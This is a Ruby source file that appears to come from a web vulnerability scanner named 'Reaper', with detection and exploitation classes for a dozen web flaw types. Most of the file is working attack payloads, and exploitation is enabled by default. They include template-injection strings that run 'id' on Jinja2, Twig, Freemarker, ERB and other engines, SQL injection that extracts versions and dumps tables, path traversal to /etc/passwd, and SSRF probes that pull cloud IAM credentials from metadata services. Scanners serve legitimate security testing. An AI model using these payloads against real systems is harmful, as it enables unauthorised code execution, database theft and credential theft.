# frozen_string_literal: true

require "json"

module Reaper
  # One class per vulnerability class. Each check is handed the requester, an
  # injection point, one parameter to poison and the point's baseline response,
  # and returns zero or more findings. Detection always diffs against the
  # baseline so an error string (or reflected marker) that was there anyway
  # never counts as a hit.
  module Checks
    Finding = Struct.new(
      :vuln, :severity, :method, :url, :param, :payload, :evidence, :location,
      keyword_init: true
    )

    # Base gives the shared plumbing: build a finding, spot a body pattern that
    # is new versus the baseline, and confirm a time delay twice so a single
    # slow response cannot raise a false positive.
    class Base
      def initialize(requester, oob = nil, **opts)
        @req  = requester
        @oob  = oob
        @opts = opts
      end

      def exploit_enabled?
        @opts.fetch(:exploit, true)
      end

      def finding(point, param, payload, evidence)
        Finding.new(
          vuln:     self.class::VULN,
          severity: self.class::SEVERITY,
          method:   point.method,
          url:      point.base_url,
          param:    param,
          payload:  payload,
          evidence: evidence.to_s[0, 160],
          location: point.location
        )
      end

      # returns the newly-appeared match, or nil if it was already in baseline
      def new_match(baseline, response, regex)
        return nil if response.body.empty?

        found = response.body[regex]
        return nil if found.nil? || baseline.body.match?(regex)

        found
      end

      # control run to set the floor, then two poisoned runs that must both
      # clear baseline + threshold. blows away network-jitter false positives.
      def time_confirmed?(point, param, control_value, payload_value, threshold_ms: 4000)
        control = @req.fire(point, param, control_value)
        return false unless control.elapsed_ms

        floor = control.elapsed_ms
        2.times do
          shot = @req.fire(point, param, payload_value)
          return false unless shot.elapsed_ms && (shot.elapsed_ms - floor) >= threshold_ms
        end
        true
      end
    end

    # -- SSTI ----------------------------------------------------------------

    class Ssti < Base
      VULN     = "SSTI"
      SEVERITY = :critical

      # 111*111 = 12321 - a product uncommon enough to not show up by accident.
      PROBES  = ['{{111*111}}', '${111*111}', '#{111*111}', '<%= 111*111 %>', '${{111*111}}'].freeze
      EXPECT  = "12321"
      RCE_OUT = /uid=\d+\([^)]*\)/

      # candidate engines per delimiter family, each with an RCE payload that
      # runs `id`. the payload that lands both proves execution and names the
      # engine, so no separate fingerprint request is needed on a hit.
      ENGINES = {
        "{{" => [
          ["Jinja2 (Python)", "{{lipsum.__globals__.os.popen('id').read()}}"],
          ["Jinja2 (Python)", "{{cycler.__init__.__globals__.os.popen('id').read()}}"],
          ["Twig (PHP)",      "{{['id']|filter('system')}}"],
          ["Twig (PHP)",      "{{['id']|map('system')|join(',')}}"],
          ["Nunjucks (Node)", "{{range.constructor(\"return global.process.mainModule.require('child_process').execSync('id')\")()}}"],
          ["Smarty (PHP)",    "{system('id')}"],
          ["Smarty (PHP)",    "{php}system('id');{/php}"]
        ],
        "<%" => [
          ["ERB (Ruby)", "<%= `id` %>"],
          ["EJS (Node)", "<%= global.process.mainModule.require('child_process').execSync('id') %>"]
        ],
        "${" => [
          ["Freemarker (Java)", "${\"freemarker.template.utility.Execute\"?new()(\"id\")}"],
          ["Spring EL (Java)",  "${T(java.lang.Runtime).getRuntime().exec('id')}"]
        ],
        '#{' => [
          ["Ruby interpolation", '#{`id`}']
        ]
      }.freeze

      # names the engine when RCE does not land: Jinja returns the Python
      # string-repeat, Twig and friends return the numeric product.
      FINGERPRINT = { probe: "{{7*'7'}}", jinja: "7777777" }.freeze

      def run(point, param, baseline)
        return [] if baseline.body.include?(EXPECT)

        probe = PROBES.find do |candidate|
          response = @req.fire(point, param, candidate)
          response.body.include?(EXPECT) && !response.body.include?(candidate)
        end
        return [] unless probe

        engine, payload, output = exploit_enabled? ? exploit(point, param, probe, baseline) : []
        detail = engine ? "engine: #{engine}; #{probe} evaluated to #{EXPECT}" : "template evaluated #{probe} to #{EXPECT}"
        out = [finding(point, param, probe, detail)]
        out << rce_finding(point, param, engine, payload, output) if output
        out
      end

      private

      def exploit(point, param, probe, baseline)
        return [] if baseline.body.match?(RCE_OUT)

        ENGINES.fetch(delimiter(probe), []).each do |name, payload|
          output = @req.fire(point, param, payload).body[RCE_OUT]
          return [name, payload, output] if output
        end
        [fingerprint(point, param, delimiter(probe), baseline), nil, nil]
      end

      def fingerprint(point, param, family, baseline)
        return nil unless family == "{{" && !baseline.body.include?(FINGERPRINT[:jinja])

        body = @req.fire(point, param, FINGERPRINT[:probe]).body
        return "Jinja2 (Python)" if body.include?(FINGERPRINT[:jinja])

        "Twig / Nunjucks / Smarty" if body.include?("49") && !baseline.body.include?("49")
      end

      def rce_finding(point, param, engine, payload, output)
        Finding.new(
          vuln: "SSTI RCE", severity: :critical, method: point.method, url: point.base_url,
          param: param, payload: payload, location: point.location,
          evidence: "#{engine} command execution confirmed - id: #{output}"
        )
      end

      def delimiter(probe)
        return "<%" if probe.include?("<%")
        return "{{" if probe.include?("{{")
        return "${" if probe.include?("${")

        '#{' if probe.include?('#{')
      end
    end

    # -- SQL injection: error-based then time-based --------------------------

    class Sqli < Base
      VULN     = "SQLi"
      SEVERITY = :high

      ERRORS = /
        you\ have\ an\ error\ in\ your\ sql\ syntax | warning:\ mysqli? |
        unclosed\ quotation\ mark | quoted\ string\ not\ properly\ terminated |
        pg::(?:syntax|undefined)error | pg_query\(\) | sqlite3::sqlexception |
        unrecognized\ token | ora-\d{5} | sqlstate\[ | odbc.+sql\ server |
        supplied\ argument\ is\ not\ a\ valid\ mysql
      /ix

      ERROR_PROBES = ["'", '"', "')", "';--", "\" OR \"1\"=\"1"].freeze

      # each time payload is paired with the engine its sleep syntax belongs to
      TIME_PROBES = [
        ["MySQL",                "' AND SLEEP(5)-- -"],
        ["MySQL",                "\" AND SLEEP(5)-- -"],
        ["PostgreSQL",           "' OR pg_sleep(5)-- -"],
        ["Microsoft SQL Server", "'; WAITFOR DELAY '0:0:5'-- -"]
      ].freeze

      # map an error fragment to the DBMS that emits it
      DBMS = [
        [/you have an error in your sql syntax|mysqli?|valid mysql|xpath syntax error/i, "MySQL"],
        [/pg::|postgresql|pg_query|invalid input syntax for/i, "PostgreSQL"],
        [/sqlite3?::|unrecognized token|sqlite_/i, "SQLite"],
        [/odbc.+sql server|microsoft ole db|incorrect syntax near|conversion failed when converting/i, "Microsoft SQL Server"],
        [/ora-\d{5}/i, "Oracle"]
      ].freeze

      # error-based version extraction: wrap the value in a marker so a leak is
      # unmistakable. 0x51415a is the hex for the marker MySQL's concat needs.
      MARK = "QAZ"
      LEAK = /QAZ[^'"<>]{2,80}/
      EXTRACT = {
        "MySQL"                => "' AND extractvalue(1,concat(0x7e,0x51415a,(select version())))-- -",
        "PostgreSQL"           => "' AND 1=cast((select 'QAZ'||version()) as int)-- -",
        "Microsoft SQL Server" => "' AND 1=convert(int,(select 'QAZ'+@@version))-- -",
        "Oracle"               => "' AND 1=utl_inaddr.get_host_name((select 'QAZ'||banner from v$version where rownum=1))-- -"
      }.freeze

      def run(point, param, baseline)
        base = point.params[param].to_s

        error = error_probe(point, param, baseline, base)
        return report_error(point, param, baseline, base, error) if error

        blind = time_probe(point, param, base)
        return report_blind(point, param, blind) if blind

        []
      end

      private

      def error_probe(point, param, baseline, base)
        ERROR_PROBES.each do |probe|
          response = @req.fire(point, param, base + probe)
          evidence = new_match(baseline, response, ERRORS)
          return [base + probe, evidence, response.body] if evidence
        end
        nil
      end

      def report_error(point, param, baseline, base, error)
        payload, evidence, body = error
        dbms   = fingerprint(body)
        detail = dbms ? "#{dbms} error surfaced: #{evidence}" : "SQL error surfaced: #{evidence}"
        out    = [finding(point, param, payload, detail)]
        if exploit_enabled?
          out << extract(point, param, baseline, base, dbms)
          out << union_dump(point, param, base, dbms)
        end
        out.compact
      end

      def union_dump(point, param, base, dbms)
        return nil unless dbms == "MySQL"

        result = UnionDump.new(@req, point, param, base).run
        return nil unless result&.tables

        Finding.new(
          vuln: "SQLi (UNION dump)", severity: :critical, method: point.method,
          url: point.base_url, param: param, location: point.location,
          payload: "#{base} UNION SELECT ... information_schema-- -",
          evidence: dump_summary(result)
        )
      end

      def dump_summary(result)
        summary = "#{result.columns} cols; tables: #{result.tables}"
        summary += "; #{result.table}(#{result.fields})" if result.fields
        summary += " => #{result.rows}" if result.rows
        summary
      end

      def time_probe(point, param, base)
        TIME_PROBES.each do |dbms, probe|
          payload = base + probe
          return [payload, dbms] if time_confirmed?(point, param, base, payload)
        end
        nil
      end

      def report_blind(point, param, blind)
        payload, dbms = blind
        [finding(point, param, payload, "~5s delay reproduced twice (time-based blind SQLi, #{dbms})")]
      end

      def fingerprint(text)
        DBMS.each { |pattern, name| return name if text.match?(pattern) }
        nil
      end

      def extract(point, param, baseline, base, dbms)
        return nil if baseline.body.include?(MARK)

        (dbms ? [dbms] : EXTRACT.keys).each do |name|
          next unless EXTRACT[name]

          payload = base + EXTRACT[name]
          leak    = @req.fire(point, param, payload).body[LEAK]
          next unless leak

          value = leak.delete_prefix(MARK).strip
          return Finding.new(
            vuln: "SQLi (data extraction)", severity: :critical, method: point.method,
            url: point.base_url, param: param, payload: payload, location: point.location,
            evidence: "#{name} version leaked via error-based injection: #{value}"
          )
        end
        nil
      end
    end

    # -- reflected XSS -------------------------------------------------------

    class Xss < Base
      VULN     = "XSS"
      SEVERITY = :high

      # unique marker with raw angle brackets. if it comes back verbatim the
      # sink did not encode it, so a real tag would land too.
      MARKER  = "r34pr"
      PAYLOAD = "#{MARKER}<x9>#{MARKER}".freeze

      def run(point, param, baseline)
        return [] if baseline.body.include?(PAYLOAD)

        response = @req.fire(point, param, PAYLOAD)
        return [] unless response.body.include?(PAYLOAD)
        # reflected <> inside a JSON response is not an HTML sink
        return [] if response.headers["content-type"].to_s.include?("json")

        [finding(point, param, PAYLOAD, "marker reflected with raw <> - unencoded HTML sink")]
      end
    end

    # -- LFI / path traversal ------------------------------------------------

    class Lfi < Base
      VULN     = "LFI"
      SEVERITY = :high

      # deep on purpose - extra ../ collapse at the filesystem root, so one
      # payload works whether the app root is 3 or 12 directories down.
      PROBES = [
        "#{'../' * 12}etc/passwd",
        "#{'....//' * 12}etc/passwd",
        "/etc/passwd",
        "#{'..%2f' * 12}etc%2fpasswd"
      ].freeze
      PASSWD = /root:.*?:0:0:/

      def run(point, param, baseline)
        PROBES.each do |probe|
          response = @req.fire(point, param, probe)
          evidence = new_match(baseline, response, PASSWD)
          return [finding(point, param, probe, "/etc/passwd read back: #{evidence}")] if evidence
        end
        []
      end
    end

    # -- command injection (time-based) --------------------------------------

    class CommandInjection < Base
      VULN     = "Command Injection"
      SEVERITY = :critical

      PROBES = ["; sleep 5", "| sleep 5", "|| sleep 5", "$(sleep 5)", "`sleep 5`", "& sleep 5 &"].freeze

      def run(point, param, baseline)
        base_value = point.params[param].to_s

        PROBES.each do |probe|
          payload = base_value + probe
          next unless time_confirmed?(point, param, base_value, payload)

          return [finding(point, param, payload, "~5s delay reproduced twice (blind OS command injection)")]
        end
        []
      end
    end

    # -- open redirect -------------------------------------------------------

    class OpenRedirect < Base
      VULN     = "Open Redirect"
      SEVERITY = :medium

      HOST     = "reaper-oob.test"
      PROBES   = ["https://#{HOST}/", "//#{HOST}/"].freeze
      HINTS    = /\A(?:url|uri|redirect|redir|return|returnurl|next|dest|destination|continue|goto|go|target|link|out|u|r)\z/i

      def run(point, param, baseline)
        return [] unless relevant?(param, point.params[param])

        PROBES.each do |probe|
          response = @req.fire(point, param, probe)
          location = response.headers["location"].to_s
          next unless redirects_to_host?(location)

          return [finding(point, param, probe, "Location -> #{location}")]
        end
        []
      end

      private

      def relevant?(param, value)
        param.match?(HINTS) || value.to_s.match?(%r{\Ahttps?://|\A/[^/]})
      end

      def redirects_to_host?(location)
        return false if location.empty?

        URI(location).host == HOST
      rescue URI::Error
        location.include?(HOST)
      end
    end

    # -- NoSQL injection -----------------------------------------------------

    class NoSqli < Base
      VULN     = "NoSQLi"
      SEVERITY = :high

      ERRORS = %r{
        mongo(?:db|error) | bson | e11000 | \$where | com\.mongodb |
        couchdberror | cast\ to\ objectid\ failed | unexpected\ token.*\$
      }ix

      PROBES = ["'", '"', "[$ne]=1", "{\"$gt\":\"\"}", "'; return true; var a='"].freeze

      def run(point, param, baseline)
        base_value = point.params[param].to_s

        PROBES.each do |probe|
          response = @req.fire(point, param, base_value + probe)
          evidence = new_match(baseline, response, ERRORS)
          return [finding(point, param, base_value + probe, "NoSQL error surfaced: #{evidence}")] if evidence
        end
        []
      end
    end

    # -- CRLF / HTTP response header injection --------------------------------

    class Crlf < Base
      VULN     = "CRLF"
      SEVERITY = :medium

      HEADER  = "x-reaper-crlf"
      # a CR/LF in the value splits the header line if the sink is unsanitised.
      # the client url-encodes these bytes; a vulnerable server decodes them
      # back before writing the header, so an extra header lands in the reply.
      SUFFIX  = "\r\nX-Reaper-Crlf: 1"

      def run(point, param, baseline)
        return [] unless baseline.headers[HEADER].nil?

        payload  = point.params[param].to_s + SUFFIX
        response = @req.fire(point, param, payload)
        return [] unless response.headers[HEADER] == "1"

        [finding(point, param, payload, "injected header reflected: #{HEADER}: 1")]
      end
    end

    # -- SSRF (in-band, file scheme) -----------------------------------------

    class Ssrf < Base
      VULN     = "SSRF"
      SEVERITY = :high

      HINTS  = /\A(?:url|uri|link|src|source|dest|destination|target|fetch|feed|callback|webhook|proxy|image|imageurl|remote|u)\z/i

      PASSWD = /root:.*?:0:0:/
      # AWS IMDS index and IAM credential doc, GCP and Azure metadata bodies
      # each carry one of these tells. IMDSv1 needs no header, so an app that
      # dereferences the link-local address hands the body straight back.
      METADATA = %r{ami-id|instance-id|iam/security-credentials|"AccessKeyId"|computeMetadata|"access_token"|"azEnvironment"|"vmId"}i

      # each probe: the url to smuggle in, the class of leak, and the signature
      # that proves the server fetched it and echoed the body. file:// is a
      # local read; the link-local hosts reach cloud instance metadata, which
      # on IMDSv1 leaks the instance's IAM credentials.
      PROBES = [
        ["file:///etc/passwd",                                              :file,     PASSWD],
        ["http://169.254.169.254/latest/meta-data/",                        :metadata, METADATA],
        ["http://metadata.google.internal/computeMetadata/v1/",             :metadata, METADATA],
        ["http://169.254.169.254/metadata/instance?api-version=2021-02-01", :metadata, METADATA]
      ].freeze

      def run(point, param, baseline)
        return [] unless relevant?(param, point.params[param])

        PROBES.each do |probe, kind, signature|
          response = @req.fire(point, param, probe)
          next unless new_match(baseline, response, signature)

          return [kind == :metadata ? metadata_finding(point, param, probe, response)
                                    : finding(point, param, probe, "fetched url content leaked: #{response.body[PASSWD]}")]
        end
        []
      end

      private

      # a body carrying IAM credentials is game over (critical); a metadata
      # index without creds still proves the app reaches the link-local service.
      def metadata_finding(point, param, probe, response)
        key = response.body[/"AccessKeyId"\s*:\s*"([^"]+)"/i, 1] ||
              response.body[/"access_token"\s*:\s*"([^"]+)"/i, 1]
        Finding.new(
          vuln:     "SSRF (cloud metadata)",
          severity: key ? :critical : :high,
          method:   point.method, url: point.base_url, param: param,
          payload:  probe, location: point.location,
          evidence: key ? "instance IAM credentials leaked via SSRF (AccessKeyId #{key})"
                        : "cloud instance metadata reachable via SSRF: #{response.body[METADATA]}"
        )
      end

      def relevant?(param, value)
        param.match?(HINTS) || value.to_s.match?(%r{\Ahttps?://|\Afile://})
      end
    end

    # -- blind SSRF (out-of-band) --------------------------------------------

    class BlindSsrf < Base
      VULN     = "Blind SSRF"
      SEVERITY = :high

      HINTS = /\A(?:url|uri|link|src|source|dest|destination|target|fetch|feed|callback|webhook|proxy|image|imageurl|remote|next|continue|u)\z/i

      def run(point, param, _baseline)
        return [] unless @oob && relevant?(param, point.params[param])

        token   = @oob.mint
        payload = @oob.payload_url(token)
        @req.fire(point, param, payload)
        return [] unless @oob.wait_for(token)

        hit = @oob.interactions(token).first
        [finding(point, param, payload, "out-of-band callback from #{hit.source} via #{hit.protocol}")]
      end

      private

      def relevant?(param, value)
        param.match?(HINTS) || value.to_s.match?(%r{\Ahttps?://})
      end
    end

    # -- XXE: external entity, in-band file read then out-of-band ------------

    class Xxe < Base
      VULN     = "XXE"
      SEVERITY = :critical

      PASSWD = /root:.*?:0:0:/

      def run(point, param, _baseline)
        # XXE targets the request body, not a single parameter - run it once
        # per point rather than once per parameter.
        return [] unless param == point.params.keys.first

        inband = fetch(point, "file:///etc/passwd")
        if inband && inband.body[PASSWD]
          return [finding(point, param, entity("file:///etc/passwd"), "external entity read /etc/passwd: #{inband.body[PASSWD]}")]
        end

        return [] unless @oob

        token = @oob.mint
        fetch(point, @oob.payload_url(token))
        return [] unless @oob.wait_for(token)

        hit = @oob.interactions(token).first
        [finding(point, param, entity(@oob.payload_url(token)), "blind XXE callback from #{hit.source} via #{hit.protocol}")]
      end

      private

      def fetch(point, uri)
        @req.raw(point.base_url, body: entity(uri), content_type: "application/xml")
      rescue StandardError
        nil
      end

      def entity(uri)
        %(<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "#{uri}">]><r>&xxe;</r>)
      end
    end

    # -- mass assignment (JSON over-posting) ---------------------------------

    class MassAssignment < Base
      VULN     = "Mass Assignment"
      SEVERITY = :high

      # privileged fields an api should never let a client set, with a
      # distinctive value so an echo back is unambiguous (not a default).
      FIELDS = {
        "is_admin"       => true,  "isAdmin"     => true,  "admin"        => true,
        "is_superuser"   => true,  "superuser"   => true,  "is_staff"     => true,
        "is_verified"    => true,  "verified"    => true,  "email_verified" => true,
        "is_active"      => true,  "active"      => true,  "enabled"      => true,
        "approved"       => true,  "is_moderator" => true,
        "role"           => "r34pr_admin", "account_type" => "r34pr_admin",
        "user_type"      => "r34pr_admin", "plan"         => "r34pr_admin",
        "permissions"    => ["r34pr_admin"], "balance"    => 1_337_000, "credit" => 1_337_000
      }.freeze

      def run(point, param, baseline)
        return [] unless point.location == :json
        # over-posting is about the whole body - run once per point
        return [] unless param == point.params.keys.first

        FIELDS.filter_map do |field, value|
          next if point.template.key?(field)

          response = @req.json(point, point.template.merge(field => value))
          next unless bound?(response, field, value) && !bound?(baseline, field, value)

          finding(point, field, "+{\"#{field}\":#{JSON.generate(value)}}",
                  "server bound and echoed the unexpected field #{field}=#{JSON.generate(value)}")
        end
      end

      private

      def bound?(response, field, value)
        data = JSON.parse(response.body)
        contains_pair?(data, field, value)
      rescue JSON::ParserError, TypeError
        response.body.to_s.include?(%("#{field}":#{JSON.generate(value)}))
      end

      def contains_pair?(node, field, value)
        case node
        when Hash
          return true if node[field] == value

          node.values.any? { |child| contains_pair?(child, field, value) }
        when Array
          node.any? { |child| contains_pair?(child, field, value) }
        else
          false
        end
      end
    end

    REGISTRY = {
      ssti:           Ssti,
      sqli:           Sqli,
      nosqli:         NoSqli,
      xss:            Xss,
      lfi:            Lfi,
      cmdi:           CommandInjection,
      ssrf:           Ssrf,
      "blind-ssrf":   BlindSsrf,
      xxe:            Xxe,
      "mass-assign":  MassAssignment,
      crlf:           Crlf,
      redirect:       OpenRedirect
    }.freeze
  end
end
